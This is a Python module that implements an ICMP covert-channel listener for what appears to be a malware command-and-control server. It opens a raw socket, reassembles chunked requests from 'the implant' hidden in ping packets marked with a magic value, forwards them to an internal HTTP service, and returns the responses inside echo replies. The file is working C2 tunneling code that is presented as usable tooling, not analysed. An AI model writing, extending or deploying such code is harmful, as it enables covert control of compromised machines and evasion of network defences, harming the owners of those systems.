import asyncio
import socket
import struct
import httpx

ICMP_MAGIC = 0x47525654  # "GRVT"
_reasm: dict[int, bytes] = {}

_http = None


def _cksum(data: bytes) -> int:
    if len(data) % 2:
        data += b"\x00"
    s = sum(struct.unpack("!%dH" % (len(data) // 2), data))
    s = (s >> 16) + (s & 0xFFFF)
    s += s >> 16
    return (~s) & 0xFFFF


async def _handle_icmp_packet(raw: bytes, addr, sock, http_port: int):
    try:
        await _handle_icmp_inner(raw, addr, sock, http_port)
    except Exception:
        import traceback; traceback.print_exc()


async def _handle_icmp_inner(raw: bytes, addr, sock, http_port: int):
    global _http
    if len(raw) < 28:
        return

    ip_hdr_len = (raw[0] & 0x0F) * 4
    icmp_data = raw[ip_hdr_len:]

    if len(icmp_data) < 12:
        return
    icmp_type = icmp_data[0]
    if icmp_type != 8:  # echo request
        return

    icmp_id = struct.unpack("!H", icmp_data[4:6])[0]
    icmp_seq = struct.unpack("!H", icmp_data[6:8])[0]
    payload = icmp_data[8:]

    if len(payload) < 4:
        return
    magic = struct.unpack("!I", payload[:4])[0]
    if magic != ICMP_MAGIC:
        return


    # The implant splits one request into packets of 1400 bytes. Packet 0..: magic,
    # then the full request size, then the request bytes. Join them by id.
    if len(payload) < 8:
        return
    want = struct.unpack("!I", payload[4:8])[0]
    chunk = payload[8:]
    buf = _reasm.get(icmp_id, b"") + chunk
    if want < 8 or want > 1_000_000:
        return
    if len(buf) < want - 8:
        _reasm[icmp_id] = buf
        if len(_reasm) > 512:
            _reasm.clear()
        return
    _reasm.pop(icmp_id, None)
    data = buf[: want - 8]
    # Framed by lengths, not separators: HTTP headers contain CRLF and a
    # newline split would cut them. path_len, hdr_len, then the raw bytes.
    if len(data) < 8:
        return
    path_len = struct.unpack("!I", data[0:4])[0]
    hdr_len = struct.unpack("!I", data[4:8])[0]
    if path_len > 4096 or hdr_len > 65536 or 8 + path_len + hdr_len > len(data):
        return
    path = data[8:8 + path_len].decode("utf-8", errors="replace") or "/"
    hdrs_str = data[8 + path_len:8 + path_len + hdr_len].decode("utf-8", errors="replace")
    body = data[8 + path_len + hdr_len:]

    headers = {}

    headers.setdefault("X-Via", "icmp")
    if hdrs_str:
        for line in hdrs_str.split("\r\n"):
            if ":" in line:
                k, v = line.split(":", 1)
                headers[k.strip()] = v.strip()

    if _http is None:
        from .http_utils import internal_client
        _http = internal_client()

    try:
        if body:
            resp = await _http.post(path, content=body, headers=headers)
        else:
            resp = await _http.get(path, headers=headers)
        resp_data = resp.content
    except Exception as e:
        print(f"[icmp] forward failed: {type(e).__name__}: {e}", flush=True)
        resp_data = b""

    reply_payload = struct.pack("!I", ICMP_MAGIC) + resp_data

    icmp_reply = struct.pack("!BBH", 0, 0, 0)  # type=echo reply, code=0, cksum placeholder
    icmp_reply += struct.pack("!HH", icmp_id, icmp_seq)
    icmp_reply += reply_payload
    ck = _cksum(icmp_reply)
    icmp_reply = struct.pack("!BBH", 0, 0, ck) + icmp_reply[4:]

    try:
        sock.sendto(icmp_reply, (addr[0], 0))
    except Exception:
        pass


async def start_icmp_listener(http_port: int = 8443):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
        sock.setblocking(False)
    except PermissionError:
        print("[!] ICMP listener requires root — skipping")
        return
    except Exception as e:
        print(f"[!] ICMP listener failed: {e}")
        return

    print("[+] ICMP transport listener active")
    loop = asyncio.get_event_loop()

    # A non-blocking socket inside run_in_executor returns at once with
    # BlockingIOError and never yields a packet. Use the event loop reader
    # instead, and drain every packet that is ready.
    def _on_readable():
        for _ in range(64):
            try:
                data, addr = sock.recvfrom(65535)
            except (BlockingIOError, InterruptedError):
                return
            except OSError:
                return
            asyncio.ensure_future(_handle_icmp_packet(data, addr, sock, http_port))

    loop.add_reader(sock.fileno(), _on_readable)
    await asyncio.Event().wait()
